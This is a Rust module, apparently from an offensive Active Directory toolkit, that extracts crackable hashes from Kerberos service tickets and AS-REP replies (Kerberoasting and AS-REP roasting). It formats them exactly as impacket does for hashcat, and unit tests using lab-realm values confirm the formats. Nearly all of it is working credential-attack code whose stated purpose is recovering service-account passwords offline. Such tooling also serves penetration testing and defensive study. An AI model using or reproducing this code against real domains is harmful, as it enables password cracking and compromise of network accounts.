//! Kerberoasting output: extract the crackable `$krb5tgs$` hash from a service ticket.
//!
//! A service ticket's `enc-part` is encrypted with the *service account's* long-term key, so an
//! offline cracker (hashcat/john) can recover that account's password from it. We parse the
//! `Ticket ::= [APPLICATION 1] SEQUENCE { tkt-vno [0], realm [1], sname [2], enc-part [3]
//! EncryptedData }` and format the enc-part exactly as impacket's `GetUserSPNs` does, which is what
//! hashcat modes 13100 (RC4), 19600 (AES128) and 19700 (AES256) consume.

use crate::asn1::{application_tag, context, Der, TAG_SEQUENCE};

#[derive(Debug, thiserror::Error)]
pub enum RoastError {
    #[error("ASN.1: {0}")]
    Asn1(#[from] crate::asn1::Asn1Error),
    #[error("ticket missing enc-part")]
    NoEncPart,
    #[error("ticket enc-part cipher too short for etype {0}")]
    ShortCipher(i32),
}

/// Parse a `Ticket` (`[APPLICATION 1]`) and format the Kerberoast hash for `user`/`realm`/`spn`.
///
/// `user` is the roasted service account's name, `realm` the domain (conventionally upper-case) and
/// `spn` the service principal name requested. The etype is read from the ticket itself.
pub fn krb5tgs_hash(
    ticket_der: &[u8],
    user: &str,
    realm: &str,
    spn: &str,
) -> Result<String, RoastError> {
    let (etype, cipher) = ticket_enc_part(ticket_der)?;
    format_krb5tgs(etype, user, realm, spn, &cipher)
}

/// Extract `(etype, cipher)` from a `Ticket`'s `enc-part [3] EncryptedData`.
fn ticket_enc_part(ticket_der: &[u8]) -> Result<(i32, Vec<u8>), RoastError> {
    let mut top = Der::new(ticket_der);
    let mut app = top.enter(application_tag(1))?;
    let mut seq = app.enter(TAG_SEQUENCE)?;
    while !seq.at_end() {
        let (tag, c) = seq.read_tlv()?;
        if tag == context(3) {
            // enc-part [3] = EncryptedData SEQUENCE { etype [0], kvno [1] OPT, cipher [2] }
            let mut ed = Der::new(c);
            let mut eds = ed.enter(TAG_SEQUENCE)?;
            let mut etype = None;
            let mut cipher = None;
            while !eds.at_end() {
                let (t, cc) = eds.read_tlv()?;
                if t == context(0) {
                    etype = Some(Der::new(cc).read_u32()? as i32);
                } else if t == context(2) {
                    cipher = Some(Der::new(cc).read_octet_string()?.to_vec());
                }
            }
            if let (Some(etype), Some(cipher)) = (etype, cipher) {
                return Ok((etype, cipher));
            }
        }
    }
    Err(RoastError::NoEncPart)
}

/// Format an AS-REP enc-part as impacket/hashcat `$krb5asrep$` (hashcat mode 18200 for RC4).
/// `etype`/`cipher` come from [`crate::client::as_rep_roast`]; `user` is the roasted account.
pub fn krb5asrep_hash(
    etype: i32,
    user: &str,
    realm: &str,
    cipher: &[u8],
) -> Result<String, RoastError> {
    if etype == 23 {
        // RC4-HMAC: cipher = checksum(16) ‖ edata.
        if cipher.len() < 16 {
            return Err(RoastError::ShortCipher(etype));
        }
        Ok(format!(
            "$krb5asrep$23${user}@{realm}:{}${}",
            hex(&cipher[..16]),
            hex(&cipher[16..])
        ))
    } else {
        // AES (17/18): cipher = edata ‖ hmac(12).
        if cipher.len() < 12 {
            return Err(RoastError::ShortCipher(etype));
        }
        let n = cipher.len();
        Ok(format!(
            "$krb5asrep${etype}${user}@{realm}:{}${}",
            hex(&cipher[n - 12..]),
            hex(&cipher[..n - 12])
        ))
    }
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

/// Format the enc-part as impacket/hashcat `$krb5tgs$` (RC4 splits off the leading 16-byte checksum;
/// AES splits off the trailing 12-byte HMAC).
fn format_krb5tgs(
    etype: i32,
    user: &str,
    realm: &str,
    spn: &str,
    cipher: &[u8],
) -> Result<String, RoastError> {
    if etype == 23 {
        // RC4-HMAC: cipher = checksum(16) ‖ edata.
        if cipher.len() < 16 {
            return Err(RoastError::ShortCipher(etype));
        }
        Ok(format!(
            "$krb5tgs$23$*{user}${realm}${spn}*${}${}",
            hex(&cipher[..16]),
            hex(&cipher[16..])
        ))
    } else {
        // AES (17/18) and others: cipher = edata ‖ hmac(12).
        if cipher.len() < 12 {
            return Err(RoastError::ShortCipher(etype));
        }
        let n = cipher.len();
        Ok(format!(
            "$krb5tgs${etype}${user}${realm}$*{spn}*${}${}",
            hex(&cipher[n - 12..]),
            hex(&cipher[..n - 12])
        ))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::asn1::{application, explicit, general_string, int, sequence};
    use crate::messages::{encrypted_data, name_type, principal_name};

    fn ticket(etype: i32, cipher: &[u8]) -> Vec<u8> {
        application(
            1,
            &sequence(&[
                explicit(0, &int(5)),
                explicit(1, &general_string("LAB.LOCAL")),
                explicit(
                    2,
                    &principal_name(name_type::SRV_INST, &["cifs", "host.lab.local"]),
                ),
                explicit(3, &encrypted_data(etype, cipher)),
            ]),
        )
    }

    #[test]
    fn rc4_format_matches_impacket() {
        // 16-byte checksum then 4 bytes of edata.
        let cipher: Vec<u8> = (0u8..20).collect();
        let t = ticket(23, &cipher);
        let h = krb5tgs_hash(&t, "svc", "LAB.LOCAL", "MSSQLSvc/db.lab.local:1433").unwrap();
        assert_eq!(
            h,
            "$krb5tgs$23$*svc$LAB.LOCAL$MSSQLSvc/db.lab.local:1433*$\
             000102030405060708090a0b0c0d0e0f$10111213"
        );
    }

    #[test]
    fn aes256_format_splits_trailing_hmac() {
        // 8 bytes of edata then a 12-byte HMAC.
        let cipher: Vec<u8> = (0u8..20).collect();
        let t = ticket(18, &cipher);
        let h = krb5tgs_hash(&t, "svc", "LAB.LOCAL", "cifs/host.lab.local").unwrap();
        // etype 18, *spn* placement, trailing 12 bytes first then the leading 8.
        assert_eq!(
            h,
            "$krb5tgs$18$svc$LAB.LOCAL$*cifs/host.lab.local*$\
             08090a0b0c0d0e0f10111213$0001020304050607"
        );
    }

    #[test]
    fn short_cipher_is_rejected() {
        let t = ticket(23, &[0u8; 8]);
        assert!(matches!(
            krb5tgs_hash(&t, "svc", "LAB.LOCAL", "cifs/x"),
            Err(RoastError::ShortCipher(23))
        ));
    }

    #[test]
    fn asrep_rc4_format_matches_impacket() {
        // 16-byte checksum then 4 bytes edata → $krb5asrep$23$user@REALM:ck$edata (hashcat 18200).
        let cipher: Vec<u8> = (0u8..20).collect();
        let h = krb5asrep_hash(23, "noauth", "LAB.LOCAL", &cipher).unwrap();
        assert_eq!(
            h,
            "$krb5asrep$23$noauth@LAB.LOCAL:\
             000102030405060708090a0b0c0d0e0f$10111213"
        );
    }

    #[test]
    fn asrep_aes_splits_trailing_hmac() {
        let cipher: Vec<u8> = (0u8..20).collect();
        let h = krb5asrep_hash(18, "noauth", "LAB.LOCAL", &cipher).unwrap();
        assert_eq!(
            h,
            "$krb5asrep$18$noauth@LAB.LOCAL:\
             08090a0b0c0d0e0f10111213$0001020304050607"
        );
    }
}
